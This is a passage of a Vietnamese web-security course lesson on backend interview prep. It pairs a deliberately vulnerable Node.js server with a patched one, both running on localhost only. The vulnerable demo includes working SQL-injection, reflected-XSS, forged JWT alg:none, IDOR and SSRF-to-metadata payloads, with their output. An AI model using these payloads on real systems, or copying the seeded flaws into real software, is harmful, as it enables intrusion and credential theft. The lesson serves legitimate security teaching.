Metadata) cho các hành động nhạy cảm dùng cookie. <strong>(T)</strong> Kiểm tra header <code>Set-Cookie</code> và viết test chặn yêu cầu đổi dữ liệu chéo trang trong CI (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>).</li>
<li><strong>"SSRF là gì và cách bảo vệ một tính năng xem trước liên kết (URL preview) hoặc webhook?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Server-Side Request Forgery (nay nằm trong <strong>A01:2025 Phân quyền hỏng</strong>, trước là A10:2021) xảy ra khi server gọi hộ tới URL do client gửi mà không giới hạn đích đến. <strong>(E)</strong> Kẻ xấu gửi <code>http://169.254.169.254/latest/meta-data/</code> hoặc <code>http://127.0.0.1:6379</code> để chạm khoá đám mây IAM hay Redis/dịch vụ quản trị nội bộ. <strong>(F)</strong> Lọc danh sách trắng giao thức (<code>https:</code>) và tên miền tin cậy nếu được; nếu phải gọi URL mở thì phân giải DNS và chặn toàn bộ dải IP loopback, link-local (<code>169.254.0.0/16</code>), IP nội bộ RFC1918, tắt chuyển hướng mù (redirect) và bật IMDSv2 trên AWS. <strong>(T)</strong> Viết unit test kiểm bộ lọc URL với IP loopback, địa chỉ metadata và redirect (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>).</li>
<li><strong>"Mass assignment (gán hàng loạt) là gì, và làm sao chặn client gửi chèn <code>role</code> hay <code>price</code>?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Mass assignment (<strong>A01:2025 Phân quyền hỏng</strong> / <strong>A06:2025 Thiết kế kém an toàn</strong>) xảy ra khi backend trải thẳng <code>req.body</code> vào câu ghi CSDL hoặc model ORM (ví dụ <code>prisma.user.update({ data: req.body })</code>) mà không lọc trường cho phép. <strong>(E)</strong> Kẻ xấu gửi <code>{"name":"An","role":"admin"}</code> lúc cập nhật hồ sơ để leo quyền, hoặc gửi <code>{"productId":"p1","price":0}</code> lúc thanh toán để sửa giá về 0. <strong>(F)</strong> Dùng danh sách trắng (allow-list) chọn rõ từng trường người dùng được sửa qua DTO/schema như Zod (ví dụ chỉ lấy <code>{ name, bio }</code>), còn mọi trường nhạy cảm (<code>role</code>, <code>price</code>, <code>total</code>, <code>ownerId</code>) phải do server tự tính hoặc đọc từ CSDL và phiên đăng nhập. <strong>(T)</strong> Viết test hồi quy gửi <code>{"role":"admin"}</code> tới <code>PATCH /api/profile</code> (và gửi <code>price</code> giả tới đơn hàng), khẳng định server từ chối/bỏ qua và cột nhạy cảm trong CSDL không đổi (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Bài 3.3</a>).</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — trả lời phỏng vấn viên rằng "CORS giúp chặn hacker gọi vào API của em."</strong> CORS <strong>chỉ do trình duyệt web thực thi</strong> để bảo vệ người dùng khỏi trang web độc đọc trộm phản hồi khác nguồn. Kẻ xấu dùng <code>curl</code>, Postman, Python hay script Node bỏ qua hoàn toàn CORS và bắn request thẳng tới backend của bạn. Đừng bao giờ coi CORS là lớp xác thực hay phân quyền — server vẫn bắt buộc phải kiểm phiên, vai trò và quyền sở hữu ở mọi tuyến bảo vệ (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>).</p></div>

<h3>4. Thực hành phỏng vấn Live-Coding (Phần 1 &amp; 2): Soi, khai thác và vá 5 lỗ hổng kinh điển trên máy</h3>
<p>Trong phỏng vấn backend Node.js thực tế, người hỏi rất hay đưa một đoạn server gọn gàng và bảo: <em>"Em tìm các lỗi bảo mật, nói cách khai thác rồi sửa giúp anh."</em> Thay vì chỉ đọc mã tĩnh trên slide, hãy chạy thật một server phỏng vấn cố ý chứa 5 lỗ hổng ngay trên <code>127.0.0.1</code>, nhìn cả 5 đòn khai thác thành công tận mắt, rồi chạy bản vá để thấy cả 5 bị chặn đứng.</p>

<div class="callout warn"><strong>Quy tắc đạo đức &amp; an toàn cho mọi demo trong bài:</strong> Toàn bộ script demo trong bài chỉ gắn cứng trên <code>127.0.0.1</code> (nội bộ máy bạn) với CSDL SQLite trong bộ nhớ và một máy chủ giả lập metadata cục bộ tại <code>127.0.0.1:18575</code>/<code>18576</code>, sau đó đóng sạch trong <code>finally</code>. Tuyệt đối không thử payload khai thác, token giả hay dò SSRF lên bất kỳ trang web, cổng trường học hay máy chủ cloud nào bạn không sở hữu hoặc chưa có văn bản cho phép.</div>

<p>Giải thích nhanh cú pháp Node.js trước khi đọc Demo 1: <code>Buffer.from(str, 'base64url')</code> mã hoá/giải mã Base64 an toàn cho URL dùng trong header và payload của JWT; mô-đun có sẵn <code>node:sqlite</code> (<code>DatabaseSync</code>) chạy không cần cờ từ Node &ge; 22.13 / 23.4 (hiện dòng <code>ExperimentalWarning</code> là bình thường; trên Node 22.5–22.12 thêm cờ <code>--experimental-sqlite</code>). Trước khi đọc <code>BUG 4</code>, hãy nhớ một JWT gồm 3 phần nối bằng dấu chấm: <code>base64url(header).base64url(payload).signature</code>. Khi giả mạo <code>alg:none</code>, kẻ xấu sửa header thành <code>{"alg":"none","typ":"JWT"}</code>, đổi payload thành <code>{"sub":"u-an","role":"admin"}</code> và bỏ trống phần chữ ký — tạo ra chuỗi <code>header.payload.</code> (có dấu chấm ở cuối, chữ ký rỗng). Nhiều thư viện JWT cũ hoặc cấu hình sai từng chấp nhận token này vì chuẩn RFC 7519 có định nghĩa thuật toán không ký <code>"none"</code> và thư viện lại tin vào trường <code>header.alg</code> của token để bỏ qua bước kiểm chữ ký. <em>Lưu ý:</em> Demo 1 và Demo 2 tự viết hàm <code>verifyToken*</code> rút gọn bằng <code>node:crypto</code> chỉ để minh hoạ rõ cơ chế mà không cần cài thêm gói ngoài; lên production tuyệt đối không tự viết hàm xác minh JWT — phải dùng thư viện đã kiểm chứng (như <code>jose</code> hoặc <code>jsonwebtoken</code>) và cố định danh sách thuật toán cho phép (ví dụ <code>algorithms: ['HS256']</code> hoặc <code>['RS256']</code>). Hãy soi kỹ 5 chỗ đánh dấu <code>BUG 1</code> tới <code>BUG 5</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/01-live-coding-audit-vuln.mjs</span>
<span class="tok-comment">// Demo phỏng vấn cục bộ (127.0.0.1:18571 + metadata giả lập 127.0.0.1:18575).</span>
<span class="tok-comment">// Mô phỏng bài live-coding 5 lỗ hổng hay gặp khi phỏng vấn và chứng minh từng đòn khai thác.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';

const APP_PORT = 18571;
const META_PORT = 18575;
const JWT_SECRET = 'demo-interview-secret-do-not-hardcode';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT, password_hash TEXT, role TEXT);
  CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT);
  CREATE TABLE invoices (id TEXT PRIMARY KEY, owner_id TEXT, total INTEGER, note TEXT);

  INSERT INTO users VALUES
    ('u-an', 'an@student.local', 'scrypt:demo-hash-an', 'student'),
    ('u-binh', 'binh@student.local', 'scrypt:demo-hash-binh', 'student'),
    ('u-admin', 'admin@lab.local', 'scrypt:demo-hash-admin', 'admin');
  INSERT INTO books VALUES (1, 'Node.js Security Basics'), (2, 'PostgreSQL Internals');
  INSERT INTO invoices VALUES
    ('inv-1', 'u-an', 200000, 'An lab fee'),
    ('inv-2', 'u-binh', 1250000, 'Binh tuition fee (PRIVATE)');
&#96;);

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj)).toString('base64url');
}

function signHs256(payload) {
  const header = b64url({ alg: 'HS256', typ: 'JWT' });
  const body = b64url(payload);
  const sig = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{header}.&#36;{body}&#96;).digest('base64url');
  return &#96;&#36;{header}.&#36;{body}.&#36;{sig}&#96;;
}

<span class="tok-comment">// BUG 4: Tin header.alg === 'none' và bỏ qua bước kiểm chữ ký!</span>
function verifyTokenVuln(authHeader) {
  const token = (authHeader || '').replace(/^Bearer /, '');
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  try {
    const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
    const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
    if (header.alg === 'none') return payload; <span class="tok-comment">// LỖ HỔNG NGHIÊM TRỌNG!</span>
    const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest('base64url');
    return parts[2] === expected ? payload : null;
  } catch {
    return null;
  }
}

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

<span class="tok-comment">// Server loopback cục bộ giả lập dịch vụ metadata đám mây (169.254.169.254)</span>
const mockMetadataServer = http.createServer((req, res) =&gt; {
  if (req.url === '/latest/meta-data/iam/credentials') {
    return sendJson(res, 200, { AccessKeyId: 'ASIA-DEMO-TEMP-KEY', SecretAccessKey: 'DEMO-INTERNAL-SECRET' });
  }
  sendJson(res, 404, { error: 'NOT_FOUND' });
});

const vulnApp = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;);

  <span class="tok-comment">// BUG 1: SQL Injection do nối chuỗi trực tiếp</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/books') {
    const q = url.searchParams.get('q') || '';
    const sql = &#96;SELECT id, title FROM books WHERE title LIKE '%&#36;{q}%'&#96;;
    const rows = db.prepare(sql).all();
    return sendJson(res, 200, { rows });
  }

  <span class="tok-comment">// BUG 2: Reflected XSS do chèn thẳng biến vào HTML chưa thoát ký tự</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/search') {
    const term = url.searchParams.get('term') || '';
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end(&#96;&lt;h1&gt;Results for: &#36;{term}&lt;/h1&gt;&#96;);
  }

  <span class="tok-comment">// Các tuyến cần đăng nhập bên dưới</span>
  const user = verifyTokenVuln(req.headers.authorization);
  if (!user) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// BUG 3: IDOR / BOLA — đã kiểm đăng nhập nhưng thiếu điều kiện owner_id</span>
  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/invoices/')) {
    const id = url.pathname.split('/').pop();
    const row = db.prepare('SELECT id, owner_id, total, note FROM invoices WHERE id = ?').get(id);
    if (!row) return sendJson(res, 404, { error: 'NOT_FOUND' });
    return sendJson(res, 200, { invoice: row });
  }

  <span class="tok-comment">// Tuyến chỉ dành cho admin (bị phá bởi BUG 4: token giả alg:none)</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/admin/stats') {
    if (user.role !== 'admin') return sendJson(res, 403, { error: 'FORBIDDEN' });
    return sendJson(res, 200, { secretRevenue: 98500000, actor: user.sub });
  }

  <span class="tok-comment">// BUG 5: SSRF — gọi fetch mù quáng tới mọi URL client gửi lên</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/preview') {
    const body = await readJson(req);
    const upstream = await fetch(body.url);
    const snippet = (await upstream.text()).slice(0, 120);
    return sendJson(res, 200, { fetchedFrom: body.url, snippet });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

await new Promise((r) =&gt; mockMetadataServer.listen(META_PORT, '127.0.0.1', r));
await new Promise((r) =&gt; vulnApp.listen(APP_PORT, '127.0.0.1', r));

try {
  const base = &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;;
  const anToken = signHs256({ sub: 'u-an', role: 'student' });

  <span class="tok-comment">// 1. Khai thác SQL Injection</span>
  const sqliPayload = encodeURIComponent("' UNION SELECT email, password_hash FROM users --");
  const r1 = await fetch(&#96;&#36;{base}/api/books?q=&#36;{sqliPayload}&#96;).then((r) =&gt; r.json());
  console.log('[1] SQLi leaked rows:', JSON.stringify(r1.rows));

  <span class="tok-comment">// 2. Khai thác Reflected XSS</span>
  const xssPayload = encodeURIComponent('&lt;img src=x onerror=alert(1)&gt;');
  const r2 = await fetch(&#96;&#36;{base}/search?term=&#36;{xssPayload}&#96;).then((r) =&gt; r.text());
  console.log('[2] Reflected XSS HTML:', r2);

  <span class="tok-comment">// 3. Khai thác IDOR / BOLA (An đọc hoá đơn học phí riêng của Bình)</span>
  const r3 = await fetch(&#96;&#36;{base}/api/invoices/inv-2&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96; },
  }).then((r) =&gt; r.json());
  console.log('[3] IDOR An read Binh invoice:', JSON.stringify(r3));

  <span class="tok-comment">// 4. Giả mạo JWT alg:none để vào /api/admin/stats</span>
  const forgedToken = &#96;&#36;{b64url({ alg: 'none', typ: 'JWT' })}.&#36;{b64url({ sub: 'u-an', role: 'admin' })}.&#96;;
  const r4 = await fetch(&#96;&#36;{base}/api/admin/stats&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{forgedToken}&#96; },
  }).then((r) =&gt; r.json());
  console.log('[4] JWT alg:none admin bypass:', JSON.stringify(r4));

  <span class="tok-comment">// 5. Khai thác SSRF đọc dịch vụ metadata giả lập cục bộ</span>
  const r5 = await fetch(&#96;&#36;{base}/api/preview&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: &#96;http://127.0.0.1:&#36;{META_PORT}/latest/meta-data/iam/credentials&#96; }),
  }).then((r) =&gt; r.json());
  console.log('[5] SSRF metadata leak:', JSON.stringify(r5));
} finally {
  vulnApp.close();
  mockMetadataServer.close();
  db.close();
}</code></pre>

<p>Chạy <code>node chay/sec-10-4-phong-van/01-live-coding-audit-vuln.mjs</code> và đọc đủ 5 dòng kết quả:</p>
<div class="out">[1] SQLi leaked rows: [{"id":1,"title":"Node.js Security Basics"},{"id":2,"title":"PostgreSQL Internals"},{"id":"admin@lab.local","title":"scrypt:demo-hash-admin"},{"id":"an@student.local","title":"scrypt:demo-hash-an"},{"id":"binh@student.local","title":"scrypt:demo-hash-binh"}]
[2] Reflected XSS HTML: &lt;h1&gt;Results for: &lt;img src=x onerror=alert(1)&gt;&lt;/h1&gt;
[3] IDOR An read Binh invoice: {"invoice":{"id":"inv-2","owner_id":"u-binh","total":1250000,"note":"Binh tuition fee (PRIVATE)"}}
[4] JWT alg:none admin bypass: {"secretRevenue":98500000,"actor":"u-an"}
[5] SSRF metadata leak: {"fetchedFrom":"http://127.0.0.1:18575/latest/meta-data/iam/credentials","snippet":"{&#92;"AccessKeyId&#92;":&#92;"ASIA-DEMO-TEMP-KEY&#92;",&#92;"SecretAccessKey&#92;":&#92;"DEMO-INTERNAL-SECRET&#92;"}"}</div>

<p>Cả năm đòn tấn công đều trót lọt chỉ trong chưa tới một giây: SQLi móc sạch bảng <code>users</code>; XSS chèn nguyên thẻ <code>&lt;img onerror=...&gt;</code>; An đọc trọn hoá đơn học phí của Bình dù có bước kiểm đăng nhập; token giả không chữ ký <code>alg:none</code> mở toang <code>/api/admin/stats</code>; và SSRF đọc ra khoá tạm từ dịch vụ metadata giả lập trên loopback.</p>
<p>Bây giờ hãy xem <strong>bản vá chuẩn phỏng vấn</strong> trong Demo 2. Có hai chi tiết Node.js rất đáng nói thành lời khi phỏng vấn: (1) <code>crypto.timingSafeEqual(expected, provided)</code> so sánh hai vùng nhớ byte có cùng độ dài trong thời gian hằng số (constant-time) để kẻ xấu không thể dò từng byte chữ ký HMAC qua thời gian phản hồi (nhắc lại: lên production phải dùng thư viện JWT đã kiểm chứng và ghim cứng <code>algorithms</code>); (2) <code>net.isIP(host) !== 0</code> từ mô-đun có sẵn <code>node:net</code> phát hiện ngay địa chỉ IP thô (như <code>127.0.0.1</code> hay <code>169.254.169.254</code>), nhưng riêng danh sách trắng tên miền (allow-list host) là <em>chưa đủ</em> để chống SSRF trên production. Một tên miền tưởng như hợp lệ vẫn có thể phân giải DNS về IP nội bộ, hoặc đổi từ IP công khai lúc kiểm tra sang <code>127.0.0.1</code> / <code>169.254.169.254</code> ngay lúc gọi thật (<strong>DNS rebinding</strong>), hay trả về mã chuyển hướng <code>302</code> trỏ vào máy nội bộ — vì vậy trên production vẫn phải phân giải DNS rồi kiểm IP đích (chặn loopback, dải RFC1918 và <code>169.254.0.0/16</code>), nối tới đúng IP đã kiểm và tắt tự động theo redirect (<code>redirect: 'manual'</code>). <em>Lưu ý: Demo 2 chỉ minh hoạ phần giao thức + allow-list host + chặn IP thô; chưa chống DNS rebinding và redirect.</em></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/02-live-coding-audit-fixed.mjs</span>
<span class="tok-comment">// Demo phỏng vấn cục bộ (127.0.0.1:18572 + metadata giả lập 127.0.0.1:18576).</span>
<span class="tok-comment">// Vá sạch cả 5 lỗ hổng live-coding và bắn lại đúng 5 đòn khai thác như Demo 1.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import net from 'node:net';
import { DatabaseSync } from 'node:sqlite';

const APP_PORT = 18572;
const META_PORT = 18576;
const JWT_SECRET = 'demo-interview-secret-do-not-hardcode';
const ALLOWED_PREVIEW_HOSTS = new Set(['docs.example.org']);

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT, password_hash TEXT, role TEXT);
  CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT);
  CREATE TABLE invoices (id TEXT PRIMARY KEY, owner_id TEXT, total INTEGER, note TEXT);

  INSERT INTO users VALUES
    ('u-an', 'an@student.local', 'scrypt:demo-hash-an', 'student'),
    ('u-binh', 'binh@student.local', 'scrypt:demo-hash-binh', 'student'),
    ('u-admin', 'admin@lab.local', 'scrypt:demo-hash-admin', 'admin');
  INSERT INTO books VALUES (1, 'Node.js Security Basics'), (2, 'PostgreSQL Internals');
  INSERT INTO invoices VALUES
    ('inv-1', 'u-an', 200000, 'An lab fee'),
    ('inv-2', 'u-binh', 1250000, 'Binh tuition fee (PRIVATE)');
&#96;);

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj)).toString('base64url');
}

function signHs256(payload) {
  const header = b64url({ alg: 'HS256', typ: 'JWT' });
  const body = b64url(payload);
  const sig = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{header}.&#36;{body}&#96;).digest('base64url');
  return &#96;&#36;{header}.&#36;{body}.&#36;{sig}&#96;;
}

<span class="tok-comment">// FIX 4: Ép danh sách trắng thuật toán (chỉ HS256) + so sánh chữ ký thời gian hằng số</span>
function verifyTokenFixed(authHeader) {
  const token = (authHeader || '').replace(/^Bearer /, '');
  const parts = token.split('.');
  if (parts.length !== 3 || !parts[2]) return null;
  try {
    const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
    if (header.alg !== 'HS256') return null; <span class="tok-comment">// Chặn alg:none hoặc đánh tráo thuật toán</span>
    const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest();
    const provided = Buffer.from(parts[2], 'base64url');
    if (expected.length !== provided.length) return null;
    if (!crypto.timingSafeEqual(expected, provided)) return null;
    return JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  } catch {
    return null;
  }
}

<span class="tok-comment">// FIX 2: Thoát thực thể HTML đúng ngữ cảnh</span>
function escapeHtml(str) {
  return String(str)
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

<span class="tok-comment">// FIX 5: Chốt chặn SSRF chặt (chỉ https, danh sách trắng tên miền công khai, cấm IP thô/localhost)</span>
function validatePreviewUrl(rawUrl) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl || ''));
  } catch {
    return { ok: false, reason: 'INVALID_URL' };
  }
  if (parsed.protocol !== 'https:') return { ok: false, reason: 'HTTPS_REQUIRED' };
  const host = parsed.hostname.toLowerCase();
  if (host === 'localhost' || host.endsWith('.local') || net.isIP(host) !== 0) {
    return { ok: false, reason: 'INTERNAL_OR_IP_BLOCKED' };
  }
  if (!ALLOWED_PREVIEW_HOSTS.has(host)) return { ok: false, reason: 'HOST_NOT_ALLOWLISTED' };
  return { ok: true, parsed };
}

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json', 'X-Content-Type-Options': 'nosniff' });
  res.end(JSON.stringify(data));
}

const mockMetadataServer = http.createServer((req, res) =&gt; {
  sendJson(res, 200, { AccessKeyId: 'ASIA-DEMO-TEMP-KEY', SecretAccessKey: 'DEMO-INTERNAL-SECRET' });
});

const fixedApp = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;);

  <span class="tok-comment">// FIX 1: Truy vấn SQL tham số hoá (ép dữ liệu vào thuần tuý là giá trị)</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/books') {
    const q = url.searchParams.get('q') || '';
    const rows = db.prepare('SELECT id, title FROM books WHERE title LIKE ?').all(&#96;%&#36;{q}%&#96;);
    return sendJson(res, 200, { rows });
  }

  <span class="tok-comment">// FIX 2: Thoát ký tự HTML + header Content-Security-Policy chặt</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/search') {
    const term = url.searchParams.get('term') || '';
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': "default-src 'self'",
      'X-Content-Type-Options': 'nosniff',
    });
    return res.end(&#96;&lt;h1&gt;Results for: &#36;{escapeHtml(term)}&lt;/h1&gt;&#96;);
  }

  const user = verifyTokenFixed(req.headers.authorization);
  if (!user) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// FIX 3: Kiểm chủ sở hữu từng bản ghi ngay trong câu truy vấn (chặn IDOR/BOLA)</span>
  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/invoices/')) {
    const id = url.pathname.split('/').pop();
    const row = db
      .prepare('SELECT id, owner_id, total, note FROM invoices WHERE id = ? AND owner_id = ?')
      .get(id, user.sub);
    if (!row) return sendJson(res, 404, { error: 'INVOICE_NOT_FOUND' });
    return sendJson(res, 200, { invoice: row });
  }

  <span class="tok-comment">// FIX 4 bảo vệ tuyến admin vì token giả alg:none đã bị chặn 401 ở trên</span>
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/admin/stats') {
    if (user.role !== 'admin') return sendJson(res, 403, { error: 'FORBIDDEN' });
    return sendJson(res, 200, { secretRevenue: 98500000, actor: user.sub });
  }

  <span class="tok-comment">// FIX 5: Kiểm URL theo danh sách trắng trước mọi lệnh fetch ra ngoài</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/preview') {
    const body = await readJson(req);
    const check = validatePreviewUrl(body.url);
    if (!check.ok) return sendJson(res, 400, { error: check.reason });
    return sendJson(res, 200, { ok: true, host: check.parsed.hostname });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

await new Promise((r) =&gt; mockMetadataServer.listen(META_PORT, '127.0.0.1', r));
await new Promise((r) =&gt; fixedApp.listen(APP_PORT, '127.0.0.1', r));

try {
  const base = &#96;http://127.0.0.1:&#36;{APP_PORT}&#96;;
  const anToken = signHs256({ sub: 'u-an', role: 'student' });

  const sqliPayload = encodeURIComponent("' UNION SELECT email, password_hash FROM users --");
  const r1 = await fetch(&#96;&#36;{base}/api/books?q=&#36;{sqliPayload}&#96;).then((r) =&gt; r.json());
  console.log('[1] SQLi blocked (0 leaked rows):', JSON.stringify(r1));

  const xssPayload = encodeURIComponent('&lt;img src=x onerror=alert(1)&gt;');
  const r2Res = await fetch(&#96;&#36;{base}/search?term=&#36;{xssPayload}&#96;);
  console.log('[2] XSS escaped HTML:', await r2Res.text(), '| CSP:', r2Res.headers.get('content-security-policy'));

  const r3Res = await fetch(&#96;&#36;{base}/api/invoices/inv-2&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96; },
  });
  console.log('[3] IDOR blocked:', r3Res.status, await r3Res.text());

  const forgedToken = &#96;&#36;{b64url({ alg: 'none', typ: 'JWT' })}.&#36;{b64url({ sub: 'u-an', role: 'admin' })}.&#96;;
  const r4Res = await fetch(&#96;&#36;{base}/api/admin/stats&#96;, {
    headers: { Authorization: &#96;Bearer &#36;{forgedToken}&#96; },
  });
  console.log('[4] JWT alg:none blocked:', r4Res.status, await r4Res.text());

  const r5Res = await fetch(&#96;&#36;{base}/api/preview&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{anToken}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: &#96;http://127.0.0.1:&#36;{META_PORT}/latest/meta-data/iam/credentials&#96; }),
  });
  console.log('[5] SSRF blocked:', r5Res.status, await r5Res.text());
} finally {
  fixedApp.close();
  mockMetadataServer.close();
  db.close();
}</code></pre>

<p>Chạy <code>node chay/sec-10-4-phong-van/02-live-coding-audit-fixed.mjs</code>:</p>
<div class="out">[1] SQLi blocked (0 leaked rows): {"rows":[]}
[2] XSS escaped HTML: &lt;h1&gt;Results for: &amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/h1&gt; | CSP: default-src 'self'
[3] IDOR blocked: 404 {"error":"INVOICE_NOT_FOUND"}
[4] JWT alg:none blocked: 401 {"error":"UNAUTHENTICATED"}
[5] SSRF blocked: 400 {"error":"HTTPS_REQUIRED"}</div>

<p>Chú ý dòng <code>[3]</code>: trả về <code>404 INVOICE_NOT_FOUND</code> (thay vì <code>403 FORBIDDEN</code>) cũng là một chi tiết rất đáng nhắc trong phỏng vấn IDOR — nó ngăn kẻ xấu thậm chí dò xem hoá đơn <code>inv-2</code> có tồn tại hay không!</p>

<h3>5. Ngân hàng câu hỏi B &amp; Thực hành (Phần 3): Mật khẩu, phiên đăng nhập, thu hồi JWT và bẫy OAuth</h3>
<p>Mảng xác thực và quản lý phiên là nơi sinh ra nhiều câu hỏi xoáy nhất trong phỏng vấn Node.js và Next.js (<a href="/courses/authentication">khoá Authentication</a>). Trước khi đọc phần hỏi–đáp và Demo 3, hãy nhìn nhanh hai chuỗi bước dưới đây để nắm chắc cơ chế <code>roleVersion</code> (<code>rv</code>) và <strong>pre-account hijacking</strong>:</p>

<p><strong>Cách <code>roleVersion</code> (<code>rv</code>) thu hồi JWT bị cắp trong 4 bước:</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1 · Đăng nhập</span><span class="lz-t">Cấp token có <code>rv = 1</code></span><span class="lz-d">CSDL lưu <code>role_version = 1</code> cho An. Lúc đăng nhập, server ký JWT chứa <code>{ sub: "u-an", rv: 1 }</code> (kèm refresh token đã băm lưu ở server).</span></div>
<div class="lz-step"><span class="lz-k">Bước 2 · Đổi mật khẩu</span><span class="lz-t">Tăng DB <code>role_version</code> 1 &rarr; 2</span><span class="lz-d">An đổi mật khẩu. Server cập nhật <code>password_hash</code>, tăng <code>role_version</code> trong CSDL từ <code>1</code> lên <code>2</code> và cấp JWT mới mang <code>rv: 2</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3 · Dùng token cũ</span><span class="lz-t">So JWT <code>rv = 1</code> với DB <code>rv = 2</code></span><span class="lz-d">Kẻ xấu gửi lại token đã đánh cắp (<code>rv: 1</code>). Middleware xác minh chữ ký xong thì đối chiếu với DB <code>role_version = 2</code> và phát hiện lệch phiên bản.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4 · Chặn tức thì</span><span class="lz-t">Trả về <code>401 SESSION_REVOKED</code></span><span class="lz-d">Mọi access token và refresh token cũ bị vô hiệu hoá ngay lập tức mà không phải chờ hết hạn <code>exp</code>, còn token mới (<code>rv: 2</code>) của An vẫn chạy bình thường.</span></div>
</div>

<p><strong>Ví dụ 3 bước về pre-account hijacking (chiếm tài khoản trước khi gộp OAuth):</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1 · Kẻ xấu đăng ký trước</span><span class="lz-t">Tạo tài khoản chưa xác thực</span><span class="lz-d">Trước khi nạn nhân tạo tài khoản, kẻ xấu đăng ký trước bằng email nạn nhân (<code>victim@fpt.edu.vn</code>) với mật khẩu <code>AttackerPass!99</code>; trạng thái là <code>email_verified = 0</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2 · Nạn nhân bấm Google</span><span class="lz-t">Gộp lỗi chỉ bật cờ xác thực</span><span class="lz-d">Nạn nhân bấm "Đăng nhập bằng Google" (<code>email_verified: true</code>). Backend viết lỗi tự gộp theo email và đổi <code>email_verified = 1</code> mà quên xoá mật khẩu cũ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3 · Hai bên cùng vào được</span><span class="lz-t">Kẻ xấu vẫn đăng nhập &rarr; Vá bằng xoá mật khẩu</span><span class="lz-d">Nạn nhân vào bằng Google còn kẻ xấu vẫn đăng nhập cùng tài khoản đó bằng <code>AttackerPass!99</code>. <strong>Cách vá:</strong> đặt <code>password_hash = NULL</code> và tăng <code>role_version</code> khi gộp OAuth vào tài khoản chưa xác thực.</span></div>
</div>

